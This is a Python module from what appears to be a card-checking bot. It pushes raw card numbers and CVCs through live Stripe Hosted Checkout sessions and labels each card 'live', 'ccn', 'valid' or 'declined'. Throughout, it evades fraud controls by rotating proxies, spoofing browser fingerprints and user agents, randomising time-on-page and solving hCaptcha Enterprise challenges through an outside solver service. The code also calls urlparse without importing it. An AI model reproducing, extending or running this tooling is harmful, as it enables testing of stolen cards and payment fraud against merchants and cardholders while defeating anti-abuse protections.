"""Stripe Hosted Checkout (payment_pages) gateway — e.g. Flowstage cs_live_ sessions."""

from __future__ import annotations

import asyncio
import os
import random
import time
import uuid
from typing import Any

from ubb import LOGS
from ubb.func import http
from ubb.func import nonecap
from ubb.func.stripe_http import raise_for_stripe_response
from ubb.func.stripe import (
    UA,
    _ccn_result,
    _identity,
    _normalize_expiry,
    _proxy_exit_ip,
    _stripe_api_error,
    _stripe_session,
    resolve_outcome,
)

_CHECKOUT_LOCKS: dict[str, asyncio.Lock] = {}

_CHECKOUT_UA = (
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) "
    "Chrome/131.0.0.0 Safari/537.36"
)


def _checkout_user_agent() -> str:
    return os.getenv("STRIPE_CHECKOUT_USER_AGENT", "").strip() or _CHECKOUT_UA


def _checkout_proxy_session(session: str | None) -> str | None:
    if not session or not http.proxy_enabled():
        return None
    if (
        http.stripe_proxy_all()
        or http.stripe_token_via_proxy()
        or http.checkout_stripe_via_proxy()
        or nonecap.solve_enabled()
    ):
        return session
    return None


def _passive_nonecap_enabled() -> bool:
    if os.getenv("STRIPE_CHECKOUT_PASSIVE_NONE_CAPTCHA", "").strip().lower() in {
        "0",
        "false",
        "no",
    }:
        return False
    return nonecap.solve_enabled()


def _checkout_debug() -> bool:
    """Verbose per-step diagnostics (exit IP, NoneCap status, verify verdict)."""
    return os.getenv("STRIPE_CHECKOUT_DEBUG", "").strip().lower() in {"1", "true", "yes"}


def _diag(msg: str, *args: Any) -> None:
    """Emit a CHECKOUT-DIAG log line when STRIPE_CHECKOUT_DEBUG is on."""
    if _checkout_debug():
        LOGS.info("CHECKOUT-DIAG " + msg, *args)


def _mask_proxy(url: str | None) -> str:
    """Redact the password in a proxy URL for safe logging (keeps host+user)."""
    if not url:
        return "none"
    try:
        p = urlparse(url)
        host = p.hostname or "?"
        port = f":{p.port}" if p.port else ""
        user = p.username or ""
        return f"{p.scheme}://{user}:***@{host}{port}" if user else f"{p.scheme}://{host}{port}"
    except Exception:
        return "?"


async def _diag_exit_ip(session: str | None, label: str) -> str | None:
    """Log the bot's exit IP at a step (proxy or direct) to spot rotation/mismatch."""
    if not _checkout_debug():
        return None
    try:
        res = await http.get("https://ipv4.icanhazip.com", session=session)
        ip = (res.text or "").strip()[:45] or None
    except Exception as exc:  # pragma: no cover - network
        ip = f"err:{exc!s}"[:60]
    via = "proxy" if http.proxy_enabled() else "direct"
    LOGS.info("CHECKOUT-DIAG exit-ip [%s] via=%s session=%s ip=%s", label, via, session, ip)
    return ip if isinstance(ip, str) and not ip.startswith("err:") else None


def _nonecap_page_url(cs_id: str) -> str:
    override = os.getenv("STRIPE_CHECKOUT_CAPTCHA_URL", "").strip()
    if override:
        return override
    return _checkout_page_url(cs_id)


def _nonecap_warning(solve: dict[str, Any]) -> str | None:
    """First NoneCap advisory code (e.g. proxy_session_refused = exit IP changed/refused).

    ``proxy_session_refused`` means the solve's exit IP moved or prior tokens were
    rejected — the tell-tale sign that a rotating proxy (Budget) breaks the
    solve-IP == submit-IP rule enterprise sitekeys enforce.
    """
    warnings = solve.get("warnings")
    if not isinstance(warnings, list):
        return None
    codes = [
        w.get("code")
        for w in warnings
        if isinstance(w, dict) and isinstance(w.get("code"), str)
    ]
    return ", ".join(c for c in codes if c) or None


def _confirm_lock(checkout_session_id: str) -> asyncio.Lock:
    lock = _CHECKOUT_LOCKS.get(checkout_session_id)
    if lock is None:
        lock = asyncio.Lock()
        _CHECKOUT_LOCKS[checkout_session_id] = lock
    return lock

def _stripe_js_headers(user_agent: str | None = None) -> dict[str, str]:
    return {
        "user-agent": user_agent or _checkout_user_agent(),
        "accept": "application/json",
        "content-type": "application/x-www-form-urlencoded",
        "origin": "https://js.stripe.com",
        "referer": "https://js.stripe.com/",
    }


def _checkout_page_url(cs_id: str) -> str:
    return f"https://checkout.stripe.com/c/pay/{cs_id}"


def extract_passive_captcha(init_body: dict[str, Any]) -> tuple[str | None, str | None]:
    """Return (sitekey, rqdata) from payment_pages init / elements_session."""
    candidates: list[Any] = [init_body.get("passive_captcha")]
    elements = init_body.get("elements_session")
    if isinstance(elements, dict):
        candidates.append(elements.get("passive_captcha"))
    for item in candidates:
        if not isinstance(item, dict):
            continue
        sitekey = item.get("sitekey") or item.get("site_key")
        rqdata = item.get("rqdata")
        if isinstance(sitekey, str) and sitekey.strip():
            rd = rqdata if isinstance(rqdata, str) and rqdata.strip() else None
            return sitekey.strip(), rd
    return None, None


def _intent_challenge_context(
    pi: dict[str, Any],
) -> tuple[str | None, str | None, str | None]:
    """site_key, rqdata, verification_url from intent_confirmation_challenge."""
    next_action = pi.get("next_action")
    if not isinstance(next_action, dict):
        return None, None, None
    sdk = next_action.get("use_stripe_sdk")
    if not isinstance(sdk, dict):
        return None, None, None
    stripe_js = sdk.get("stripe_js")
    if isinstance(stripe_js, dict):
        sitekey = stripe_js.get("site_key") or stripe_js.get("sitekey")
        rqdata = stripe_js.get("rqdata")
        vurl = stripe_js.get("verification_url")
        sk = sitekey.strip() if isinstance(sitekey, str) and sitekey.strip() else None
        rd = rqdata if isinstance(rqdata, str) and rqdata.strip() else None
        vu = vurl.strip() if isinstance(vurl, str) and vurl.strip() else None
        if sk or rd or vu:
            return sk, rd, vu
    for key in ("stripe_js_site_key", "site_key", "sitekey"):
        value = sdk.get(key)
        if isinstance(value, str) and value.strip():
            return value.strip(), None, None
    return None, None, None


def _challenge_sitekey(pi: dict[str, Any], fallback: str | None) -> str | None:
    sitekey, _, _ = _intent_challenge_context(pi)
    return sitekey or fallback


def resolve_checkout_session_id(override: str | None = None) -> str:
    if override and override.strip():
        return override.strip()
    raw = os.getenv("STRIPE_CHECKOUT_SESSION_ID", "").strip()
    if raw:
        return raw
    raise ValueError(
        "Paste a checkout.stripe.com link (cs_live_…) in .st, or set STRIPE_CHECKOUT_SESSION_ID."
    )


def _api_version() -> str:
    return os.getenv("STRIPE_API_VERSION", "2026-09-30.endive").strip()


def _expected_amount_cents() -> int:
    raw = os.getenv("STRIPE_CHECKOUT_EXPECTED_AMOUNT", "2000").strip()
    if raw.isdigit():
        return int(raw)
    return 2000


def _expected_amount_from_init(init_body: dict[str, Any]) -> int:
    """Amount Stripe expects on confirm — read from the live session, not hardcoded.

    An explicit ``STRIPE_CHECKOUT_EXPECTED_AMOUNT`` wins. Otherwise use the latest
    invoice/total the session reports (handles adaptive pricing to a local currency
    and invoice drift from reusing one cs_live), avoiding checkout_amount_mismatch.
    """
    override = os.getenv("STRIPE_CHECKOUT_EXPECTED_AMOUNT", "").strip()
    if override.isdigit():
        return int(override)

    ap = init_body.get("adaptive_pricing_info")
    if isinstance(ap, dict):
        pres = ap.get("active_presentment_currency")
        integ = ap.get("integration_currency")
        if pres and integ and pres != integ:
            for opt in ap.get("local_currency_options") or []:
                if (
                    isinstance(opt, dict)
                    and opt.get("currency") == pres
                    and isinstance(opt.get("amount"), int)
                ):
                    return opt["amount"]

    for path in (("total_summary", "total"), ("invoice", "amount_due")):
        node: Any = init_body
        for key in path:
            node = node.get(key) if isinstance(node, dict) else None
        if isinstance(node, int):
            return node

    pi = init_body.get("payment_intent")
    if isinstance(pi, dict) and isinstance(pi.get("amount"), int):
        return pi["amount"]

    return _expected_amount_cents()


def _billing_identity() -> dict[str, str]:
    base = _identity()
    email = os.getenv("STRIPE_CHECKOUT_EMAIL", "").strip() or base["email"]
    name = os.getenv("STRIPE_CHECKOUT_BILLING_NAME", "").strip() or base["name"]
    return {"name": name, "email": email}


def _checkout_billing_address() -> dict[str, str]:
    return {
        "country": os.getenv("STRIPE_CHECKOUT_COUNTRY", "US").strip() or "US",
        "postal_code": os.getenv("STRIPE_CHECKOUT_POSTAL", "10003").strip() or "10003",
    }


def _flatten(prefix: str, value: Any, out: list[tuple[str, str]]) -> None:
    if isinstance(value, dict):
        for key, child in value.items():
            _flatten(f"{prefix}[{key}]", child, out)
    elif isinstance(value, list):
        for idx, child in enumerate(value):
            _flatten(f"{prefix}[{idx}]", child, out)
    else:
        out.append((prefix, str(value)))


def _encode_form(fields: dict[str, Any]) -> dict[str, str]:
    pairs: list[tuple[str, str]] = []
    for key, value in fields.items():
        if value is None:
            continue
        _flatten(key, value, pairs)
    return dict(pairs)


def _init_fields(pk: str, stripe_js_id: str) -> dict[str, Any]:
    return {
        "browser_locale": os.getenv("STRIPE_CHECKOUT_LOCALE", "en-GB"),
        "browser_timezone": os.getenv("STRIPE_CHECKOUT_TIMEZONE", "Asia/Calcutta"),
        "elements_session_client[client_betas][0]": "checkout_guacamole",
        "elements_session_client[client_betas][1]": "google_pay_beta_1",
        "elements_session_client[elements_init_source]": "custom_checkout",
        "elements_session_client[referrer_host]": "checkout.stripe.com",
        "elements_session_client[stripe_js_id]": stripe_js_id,
        "elements_session_client[locale]": os.getenv("STRIPE_CHECKOUT_LOCALE", "en-GB"),
        "elements_session_client[is_aggregation_expected]": "true",
        "elements_options_client[saved_payment_method][enable_save]": "auto",
        "elements_options_client[saved_payment_method][enable_redisplay]": "auto",
        "key": pk,
        "_stripe_version": _api_version(),
    }


def _card_from_pm(pm: Any) -> dict[str, Any]:
    if not isinstance(pm, dict):
        return {}
    card = pm.get("card")
    return card if isinstance(card, dict) else {}


def resolve_payment_intent_outcome(pi: dict[str, Any]) -> tuple[str, str]:
    """Map PaymentIntent JSON to bot outcome + message."""
    status = pi.get("status")
    if status == "succeeded":
        return "live", "Payment succeeded"

    err = pi.get("last_payment_error")
    if isinstance(err, dict):
        message = str(err.get("message") or err.get("code") or "Payment failed")
        if "captcha challenge failed" in message.lower():
            return (
                "challenge",
                f"{message} (use fresh cs_live_ link, rimeproxies/trueproxies sticky + STRIPE_CHECKOUT_VIA_PROXY=1, or retry)",
            )
        code = err.get("code")
        decline = err.get("decline_code")
        if isinstance(code, str):
            oc = resolve_outcome("", token_error_code=code, token_decline_code=decline if isinstance(decline, str) else None)
            if oc == "ccn":
                return "ccn", message
        if isinstance(decline, str):
            oc = resolve_outcome("", token_decline_code=decline)
            if oc == "ccn":
                return "ccn", message
            if decline == "insufficient_funds":
                return "valid", message
            if decline in {"incorrect_number", "invalid_number"}:
                return "declined", message
        if code == "incorrect_number":
            return "declined", message
        if code in {"card_declined", "generic_decline"}:
            return "declined", message
        return "declined", message

    next_action = pi.get("next_action")
    if status == "requires_action" and isinstance(next_action, dict):
        sdk = next_action.get("use_stripe_sdk")
        if isinstance(sdk, dict) and sdk.get("type") == "intent_confirmation_challenge":
            return (
                "challenge",
                "Checkout requires hCaptcha (set STRIPE_PASSIVE_CAPTCHA_TOKEN from browser or retry in browser).",
            )
        return "challenge", f"Payment requires action: {next_action.get('type')}"

    if status == "requires_payment_method":
        return "declined", "No payment method attached; previous attempt failed"

    return "declined", f"PaymentIntent status: {status}"


def _extract_payment_intent(body: dict[str, Any]) -> dict[str, Any] | None:
    pi = body.get("payment_intent")
    if isinstance(pi, dict):
        return pi
    return None


async def _fingerprint(
    proxy_session: str | None,
    *,
    user_agent: str | None = None,
) -> tuple[str, str, str]:
    res = await http.post(
        "https://m.stripe.com/6",
        pdata={},
        headers={
            "user-agent": user_agent or _checkout_user_agent(),
            "accept": "application/json, text/plain, */*",
            "content-type": "application/x-www-form-urlencoded",
        },
        session=proxy_session,
    )
    raise_for_stripe_response(res, "Stripe fingerprint")
    fp_body = res.json()
    if not isinstance(fp_body, dict):
        raise ValueError(f"Stripe fingerprint failed: {res.text[:200]}")
    for key in ("guid", "muid", "sid"):
        if key not in fp_body:
            raise ValueError(f"Stripe fingerprint failed: {res.text[:200]}")
    return fp_body["guid"], fp_body["muid"], fp_body["sid"]


async def _retrieve_payment_page(
    cs_id: str,
    pk: str,
    proxy_session: str | None,
    *,
    user_agent: str | None = None,
) -> dict[str, Any]:
    """GET payment_pages session — browser polls this after verify_challenge."""
    from urllib.parse import urlencode

    qs = urlencode({"key": pk, "_stripe_version": _api_version()})
    url = f"https://api.stripe.com/v1/payment_pages/{cs_id}?{qs}"
    res = await http.get(
        url,
        headers=_stripe_js_headers(user_agent),
        session=proxy_session,
    )
    raise_for_stripe_response(res, "Checkout payment_page")
    body = res.json()
    if not isinstance(body, dict):
        raise ValueError(f"payment_pages GET failed: {res.text[:300]}")
    if body.get("error"):
        raise ValueError(f"payment_pages GET: {_stripe_api_error(body, res.text[:300])}")
    return body


async def _init_session(
    cs_id: str,
    pk: str,
    stripe_js_id: str,
    proxy_session: str | None,
    *,
    user_agent: str | None = None,
) -> dict[str, Any]:
    url = f"https://api.stripe.com/v1/payment_pages/{cs_id}/init"
    res = await http.post(
        url,
        pdata=_encode_form(_init_fields(pk, stripe_js_id)),
        headers=_stripe_js_headers(user_agent),
        session=proxy_session,
    )
    raise_for_stripe_response(res, "Checkout init")
    body = res.json()
    if not isinstance(body, dict):
        raise ValueError(f"Checkout init failed: {res.text[:300]}")
    if body.get("error"):
        raise ValueError(f"Checkout init: {_stripe_api_error(body, res.text[:300])}")
    return body


def _confirm_fields(
    *,
    pk: str,
    cs_id: str,
    stripe_js_id: str,
    init_body: dict[str, Any],
    guid: str,
    muid: str,
    sid: str,
    identity: dict[str, str],
    billing: dict[str, str],
    number: str,
    month: str,
    year: str,
    cvc: str,
    passive_captcha_token: str | None = None,
) -> dict[str, Any]:
    elements = init_body.get("elements_session") if isinstance(init_body.get("elements_session"), dict) else {}
    elements_session_id = elements.get("session_id") or f"elements_session_{uuid.uuid4().hex[:10]}"
    config_id = init_body.get("config_id") or elements.get("config_id") or ""
    elements_config_id = elements.get("config_id") or config_id
    checkout_config_id = os.getenv("STRIPE_CHECKOUT_CONFIG_ID", "").strip() or config_id
    return_url = init_body.get("url") or init_body.get("stripe_hosted_url") or f"https://checkout.stripe.com/c/pay/{cs_id}"

    fields: dict[str, Any] = {
        "guid": guid,
        "muid": muid,
        "sid": sid,
        "payment_method_data[billing_details][name]": identity["name"],
        "payment_method_data[billing_details][address][postal_code]": billing["postal_code"],
        "payment_method_data[billing_details][address][country]": billing["country"],
        "payment_method_data[billing_details][email]": identity["email"],
        "payment_method_data[type]": "card",
        "payment_method_data[card][number]": number,
        "payment_method_data[card][cvc]": cvc,
        "payment_method_data[card][exp_year]": year,
        "payment_method_data[card][exp_month]": month,
        "payment_method_data[allow_redisplay]": "unspecified",
        "payment_method_data[pasted_fields]": "number",
        "payment_method_data[payment_user_agent]": "stripe.js/409dbefc85; stripe-js-v3/409dbefc85; checkout",
        "payment_method_data[referrer]": "https://checkout.stripe.com",
        "payment_method_data[time_on_page]": str(random.randint(40_000, 900_000)),
        "payment_method_data[client_attribution_metadata][client_session_id]": stripe_js_id,
        "payment_method_data[client_attribution_metadata][checkout_session_id]": cs_id,
        "payment_method_data[client_attribution_metadata][merchant_integration_source]": "checkout",
        "payment_method_data[client_attribution_metadata][merchant_integration_version]": "hosted_checkout",
        "payment_method_data[client_attribution_metadata][merchant_integration_subtype]": "payment-form-element",
        "payment_method_data[client_attribution_metadata][payment_method_selection_flow]": "automatic",
        "payment_method_data[client_attribution_metadata][elements_session_id]": elements_session_id,
        "payment_method_data[client_attribution_metadata][elements_session_config_id]": elements_config_id,
        "payment_method_data[client_attribution_metadata][checkout_config_id]": checkout_config_id,
        "payment_method_data[client_attribution_metadata][merchant_integration_additional_elements][0]": "paymentForm",
        "payment_method_data[guid]": guid,
        "payment_method_data[muid]": muid,
        "payment_method_data[sid]": sid,
        "expected_amount": str(_expected_amount_from_init(init_body)),
        "expected_payment_method_type": "card",
        "return_url": return_url,
        "had_webmcp_usage": "false",
        "elements_session_client[client_betas][0]": "checkout_guacamole",
        "elements_session_client[client_betas][1]": "google_pay_beta_1",
        "elements_session_client[elements_init_source]": "custom_checkout",
        "elements_session_client[referrer_host]": "checkout.stripe.com",
        "elements_session_client[session_id]": elements_session_id,
        "elements_session_client[stripe_js_id]": stripe_js_id,
        "elements_session_client[locale]": os.getenv("STRIPE_CHECKOUT_LOCALE", "en-GB"),
        "elements_session_client[is_aggregation_expected]": "true",
        "elements_options_client[saved_payment_method][enable_save]": "auto",
        "elements_options_client[saved_payment_method][enable_redisplay]": "auto",
        "client_attribution_metadata[client_session_id]": stripe_js_id,
        "client_attribution_metadata[checkout_session_id]": cs_id,
        "client_attribution_metadata[merchant_integration_source]": "checkout",
        "client_attribution_metadata[merchant_integration_version]": "hosted_checkout",
        "client_attribution_metadata[payment_method_selection_flow]": "automatic",
        "client_attribution_metadata[checkout_config_id]": checkout_config_id,
        "client_attribution_metadata[merchant_integration_subtype]": "payment-form-element",
        "client_attribution_metadata[elements_session_id]": elements_session_id,
        "client_attribution_metadata[elements_session_config_id]": elements_config_id,
        "link_brand": "link",
        "key": pk,
        "_stripe_version": _api_version(),
    }

    captcha = passive_captcha_token or os.getenv("STRIPE_PASSIVE_CAPTCHA_TOKEN", "").strip()
    if captcha:
        fields["passive_captcha_token"] = captcha
    px3 = os.getenv("STRIPE_PX3", "").strip()
    if px3:
        fields["px3"] = px3
    pxvid = os.getenv("STRIPE_PXVID", "").strip()
    if pxvid:
        fields["pxvid"] = pxvid
    rv = os.getenv("STRIPE_CHECKOUT_RV_TIMESTAMP", "").strip()
    if rv:
        fields["rv_timestamp"] = rv

    return fields


async def _nonecap_token(
    init_body: dict[str, Any],
    cs_id: str,
    proxy_session: str | None,
) -> tuple[str | None, str | None]:
    """Solve passive hCaptcha when NoneCap is configured. Returns (token, user_agent)."""
    if (
        not nonecap.solve_enabled()
        or not _passive_nonecap_enabled()
        or os.getenv("STRIPE_PASSIVE_CAPTCHA_TOKEN", "").strip()
    ):
        return None, None
    sitekey, rqdata = extract_passive_captcha(init_body)
    if not sitekey:
        return None, None
    solve = await nonecap.solve_hcaptcha_enterprise(
        sitekey=sitekey,
        page_url=_nonecap_page_url(cs_id),
        rqdata=rqdata,
        proxy_session=proxy_session,
        user_agent=_checkout_user_agent(),
    )
    token = solve.get("token")
    if not isinstance(token, str) or not token.strip():
        return None, None
    ua = solve.get("user_agent")
    return token.strip(), ua if isinstance(ua, str) and ua.strip() else None


def build_verify_challenge_form(
    *,
    client_secret: str,
    pk: str,
    challenge_token: str,
    challenge_ekey: str | None = None,
) -> dict[str, str]:
    """Stripe ``intent_confirmation_challenge`` verify_challenge body.

    Field order + empty ``challenge_response_ekey`` match the browser capture:
    ``challenge_response_token`` → ``challenge_response_ekey`` → ``client_secret`` → …
    """
    return {
        "challenge_response_token": challenge_token,
        "challenge_response_ekey": challenge_ekey or "",
        "client_secret": client_secret,
        "captcha_vendor_name": "hcaptcha",
        "key": pk,
        "_stripe_version": _api_version(),
    }


async def _verify_pi_challenge(
    pi: dict[str, Any],
    *,
    pk: str,
    captcha_token: str,
    captcha_ekey: str | None,
    proxy_session: str | None,
    user_agent: str | None,
) -> dict[str, Any]:
    pi_id = pi.get("id")
    client_secret = pi.get("client_secret")
    if not isinstance(pi_id, str) or not isinstance(client_secret, str):
        raise ValueError("PaymentIntent missing id or client_secret for verify_challenge")
    _, _, verification_url = _intent_challenge_context(pi)
    if verification_url and verification_url.startswith("/"):
        url = f"https://api.stripe.com{verification_url}"
    else:
        url = f"https://api.stripe.com/v1/payment_intents/{pi_id}/verify_challenge"
    pdata = build_verify_challenge_form(
        client_secret=client_secret,
        pk=pk,
        challenge_token=captcha_token,
        challenge_ekey=captcha_ekey,
    )
    res = await http.post(
        url,
        pdata=pdata,
        headers=_stripe_js_headers(user_agent),
        session=proxy_session,
    )
    raise_for_stripe_response(res, "verify_challenge")
    body = res.json()
    if not isinstance(body, dict):
        raise ValueError(f"verify_challenge failed: {res.text[:300]}")
    if body.get("error"):
        raise ValueError(f"verify_challenge: {_stripe_api_error(body, res.text[:300])}")
    if body.get("object") == "payment_intent":
        return body
    updated = body.get("payment_intent")
    if isinstance(updated, dict):
        return updated
    return pi


def _checkout_result_from_pi(
    pi: dict[str, Any],
    *,
    display_amount: int,
    started: float,
    session: str | None,
) -> dict[str, Any]:
    outcome, message = resolve_payment_intent_outcome(pi)
    pm = pi.get("payment_method") or (pi.get("last_payment_error") or {}).get("payment_method")
    card = _card_from_pm(pm if isinstance(pm, dict) else None)
    if not card and isinstance(pi.get("last_payment_error"), dict):
        card = _card_from_pm(pi["last_payment_error"].get("payment_method"))
    cvc_check = card.get("cvc_check") if card else None
    if not isinstance(cvc_check, str):
        cvc_check = None
    proxy_ip = None  # filled by caller if needed
    return {
        "outcome": outcome,
        "message": message,
        "brand": card.get("brand") if card else None,
        "country": card.get("country") if card else None,
        "cvc_check": cvc_check,
        "client_ip": None,
        "proxy_ip": proxy_ip,
        "amount": display_amount,
        "elapsed": round(time.perf_counter() - started, 2),
    }


async def check_card_checkout(
    number: str,
    month: str,
    year: str,
    cvc: str,
    *,
    publishable_key: str,
    checkout_session_id: str | None = None,
    session: str | None = None,
) -> dict[str, Any]:
    """Confirm a Hosted Checkout session with raw card fields (one PI per cs_live session)."""
    started = time.perf_counter()
    month, year = _normalize_expiry(month, year)
    cs_id = resolve_checkout_session_id(checkout_session_id)
    pk = publishable_key
    stripe_js_id = os.getenv("STRIPE_STRIPE_JS_ID", "").strip() or str(uuid.uuid4())
    identity = _billing_identity()
    billing = _checkout_billing_address()
    amount_cents = _expected_amount_cents()
    display_amount = amount_cents // 100 if amount_cents >= 100 else amount_cents

    proxy_session = _checkout_proxy_session(session)
    stripe_ua = _checkout_user_agent()

    _diag(
        "start cs=%s proxy_enabled=%s mode=%s via_proxy=%s proxy=%s session=%s ua=%s",
        cs_id,
        http.proxy_enabled(),
        os.getenv("PROXY_SESSION_MODE", "iproyal").strip() or "iproyal",
        http.checkout_stripe_via_proxy(),
        _mask_proxy(http.sticky_proxy_url(proxy_session)),
        proxy_session,
        stripe_ua[:60],
    )

    async with _confirm_lock(cs_id):
        guid, muid, sid = await _fingerprint(
            proxy_session,
            user_agent=stripe_ua,
        )
        _diag("fingerprint guid=%s muid=%s sid=%s", bool(guid), bool(muid), bool(sid))
        init_body = await _init_session(cs_id, pk, stripe_js_id, proxy_session, user_agent=stripe_ua)
        amount_cents = _expected_amount_from_init(init_body)
        display_amount = amount_cents // 100 if amount_cents >= 100 else amount_cents
        if _checkout_debug():
            p_sitekey, p_rqdata = extract_passive_captcha(init_body)
            ch_key, ch_rq, _ = _intent_challenge_context(_extract_payment_intent(init_body) or {})
            _diag(
                "init amount=%s passive_sitekey=%s passive_rqdata=%s challenge_sitekey=%s",
                amount_cents,
                (p_sitekey or "none")[:12],
                bool(p_rqdata),
                (ch_key or "none")[:12],
            )
        passive_token, solve_ua = await _nonecap_token(init_body, cs_id, proxy_session)
        _diag("passive-solve token=%s ua_override=%s", bool(passive_token), bool(solve_ua))
        if solve_ua:
            stripe_ua = solve_ua

        await _diag_exit_ip(proxy_session, "pre-confirm")

        confirm_url = f"https://api.stripe.com/v1/payment_pages/{cs_id}/confirm"
        confirm_pdata = _encode_form(
            _confirm_fields(
                pk=pk,
                cs_id=cs_id,
                stripe_js_id=stripe_js_id,
                init_body=init_body,
                guid=guid,
                muid=muid,
                sid=sid,
                identity=identity,
                billing=billing,
                number=number,
                month=month,
                year=year,
                cvc=cvc,
                passive_captcha_token=passive_token,
            )
        )
        confirm_res = await http.post(
            confirm_url,
            pdata=confirm_pdata,
            headers=_stripe_js_headers(stripe_ua),
            session=proxy_session,
        )
        raise_for_stripe_response(confirm_res, "Checkout confirm")
        confirm_body = confirm_res.json()
        if not isinstance(confirm_body, dict):
            raise ValueError(f"Checkout confirm failed: {confirm_res.text[:300]}")
        if _checkout_debug():
            _err = confirm_body.get("error")
            _pi0 = _extract_payment_intent(confirm_body)
            _diag(
                "confirm http=%s error=%s pi_status=%s next_action=%s",
                confirm_res.status_code,
                (_err.get("code") if isinstance(_err, dict) else None),
                (_pi0.get("status") if isinstance(_pi0, dict) else None),
                bool(isinstance(_pi0, dict) and _pi0.get("next_action")),
            )

        if confirm_body.get("error"):
            err = confirm_body["error"]
            if isinstance(err, dict) and err.get("code") in {"incorrect_cvc", "invalid_cvc"}:
                proxy_ip = await _proxy_exit_ip(session) if http.proxy_enabled() else None
                return _ccn_result(
                    message=str(err.get("message") or err.get("code")),
                    brand=None,
                    country=None,
                    client_ip=None,
                    proxy_ip=proxy_ip,
                    cvc_check=None,
                    amount=display_amount,
                    started=started,
                )
            raise ValueError(f"Checkout confirm: {_stripe_api_error(confirm_body, confirm_res.text[:300])}")

        pi = _extract_payment_intent(confirm_body)
        if pi is None:
            raise ValueError("Checkout confirm response missing payment_intent")

        outcome, message = resolve_payment_intent_outcome(pi)
        verified_challenge = False
        challenge_solve_id: str | None = None
        solve_warning: str | None = None
        if outcome == "challenge" and nonecap.solve_enabled():
            ch_sitekey, ch_rqdata, _ = _intent_challenge_context(pi)
            sitekey, init_rqdata = extract_passive_captcha(init_body)
            sitekey = ch_sitekey or sitekey
            rqdata = ch_rqdata or init_rqdata
            _diag(
                "challenge-detected sitekey=%s rqdata=%s nonecap_enabled=%s",
                (sitekey or "none")[:12],
                bool(rqdata),
                nonecap.solve_enabled(),
            )
            if sitekey:
                _diag(
                    "nonecap request page_url=%s proxy=%s",
                    _nonecap_page_url(cs_id),
                    _mask_proxy(http.sticky_proxy_url(proxy_session)),
                )
                ip_before = await _diag_exit_ip(proxy_session, "before-solve")
                solve = await nonecap.solve_hcaptcha_enterprise(
                    sitekey=sitekey,
                    page_url=_nonecap_page_url(cs_id),
                    rqdata=rqdata,
                    proxy_session=proxy_session,
                    user_agent=stripe_ua,
                )
                if isinstance(solve.get("id"), str):
                    challenge_solve_id = solve["id"]
                solve_warning = _nonecap_warning(solve)
                if _checkout_debug():
                    LOGS.info(
                        "CHECKOUT-DIAG nonecap solve id=%s status=%s token=%s warnings=%s "
                        "queue_ms=%s resolve_ms=%s sitekey=%s",
                        solve.get("id"),
                        solve.get("status"),
                        "yes" if solve.get("token") else "no",
                        solve_warning or "none",
                        solve.get("queue_ms"),
                        solve.get("resolve_ms"),
                        sitekey,
                    )
                    ip_after = await _diag_exit_ip(proxy_session, "after-solve")
                    if ip_before and ip_after and ip_before != ip_after:
                        LOGS.warning(
                            "CHECKOUT-DIAG PROXY ROTATED mid-solve: %s -> %s "
                            "(Budget is rotating — NoneCap/submit IPs differ). Use Residential sticky.",
                            ip_before,
                            ip_after,
                        )
                token = solve.get("token")
                if isinstance(token, str) and token.strip():
                    challenge_token = token.strip()
                    if isinstance(solve.get("user_agent"), str):
                        stripe_ua = solve["user_agent"]
                    ekey = solve.get("ekey")
                    ekey_s = ekey.strip() if isinstance(ekey, str) and ekey.strip() else None
                    try:
                        pi = await _verify_pi_challenge(
                            pi,
                            pk=pk,
                            captcha_token=challenge_token,
                            captcha_ekey=ekey_s,
                            proxy_session=proxy_session,
                            user_agent=stripe_ua,
                        )
                        verified_challenge = True
                        outcome, message = resolve_payment_intent_outcome(pi)
                        _diag(
                            "verify_challenge done pi_status=%s outcome=%s msg=%s",
                            pi.get("status"),
                            outcome,
                            (message or "")[:100],
                        )
                    except ValueError as exc:
                        message = str(exc)
                        _diag("verify_challenge raised: %s", str(exc)[:160])
                else:
                    _diag("nonecap no usable token (status=%s)", solve.get("status"))
            else:
                message = (
                    "Checkout challenge missing site_key in PaymentIntent "
                    "(NoneCap could not run)."
                )

        # The verify_challenge response is terminal (browser flow: confirm →
        # verify_challenge → resolved PI). Do NOT re-confirm — a second confirm
        # submits the card again and Stripe issues a fresh challenge, clobbering
        # the real result. Only poll payment_pages if verify left it unresolved.
        if verified_challenge and outcome == "challenge":
            try:
                page_body = await _retrieve_payment_page(
                    cs_id,
                    pk,
                    proxy_session,
                    user_agent=stripe_ua,
                )
                pi_polled = _extract_payment_intent(page_body)
                if pi_polled is not None:
                    pi = pi_polled
                    outcome, message = resolve_payment_intent_outcome(pi)
                _diag("poll payment_pages outcome=%s msg=%s", outcome, (message or "")[:100])
            except ValueError as exc:
                _diag("poll payment_pages raised: %s", str(exc)[:120])

        # Report the challenge-token outcome to NoneCap (free; sharpens solves).
        if challenge_solve_id:
            accepted = outcome != "challenge"
            _diag("nonecap feedback solve=%s accepted=%s", challenge_solve_id, accepted)
            await nonecap.report_feedback(challenge_solve_id, accepted=accepted)

        # One-line verdict so logs say plainly WHO failed: NoneCap vs proxy vs card.
        if _checkout_debug() and challenge_solve_id:
            if not verified_challenge:
                verdict = "NONECAP-SOLVE-FAILED (no usable token / verify raised)"
            elif outcome == "challenge" and "captcha challenge failed" in message.lower():
                verdict = (
                    "CAPTCHA-TOKEN-REJECTED by Stripe — token solved but not accepted. "
                    "If exit IP was stable this is token quality / IP-mismatch (rotating proxy); "
                    "if PROXY ROTATED logged above, it's the proxy."
                )
            elif outcome == "challenge":
                verdict = "STILL-CHALLENGE after verify (re-challenged)"
            else:
                verdict = f"CAPTCHA-PASSED — card result: {outcome} ({message[:80]})"
            LOGS.info(
                "CHECKOUT-DIAG verdict cs=%s pi=%s solve=%s -> %s",
                cs_id,
                pi.get("id"),
                challenge_solve_id,
                verdict,
            )

        result = _checkout_result_from_pi(
            pi,
            display_amount=display_amount,
            started=started,
            session=session,
        )
        if outcome == "challenge" and nonecap.solve_enabled():
            if solve_warning:
                result["message"] = f"{result.get('message') or message} [NoneCap: {solve_warning}]"
            elif "captcha challenge failed" not in message.lower():
                if verified_challenge:
                    result["message"] = (
                        "hCaptcha token rejected by Stripe Radar — verify_challenge "
                        "re-challenged instead of resolving. Token passed hCaptcha but "
                        "Stripe did not accept it (card/IP risk). Retry or use a fresh card."
                    )
                else:
                    result["message"] = (
                        f"{message} (NoneCap/verify did not clear the challenge — "
                        "check sticky proxy + STRIPE_CHECKOUT_VIA_PROXY=1.)"
                    )
        result["proxy_ip"] = await _proxy_exit_ip(session) if http.proxy_enabled() else None
        return result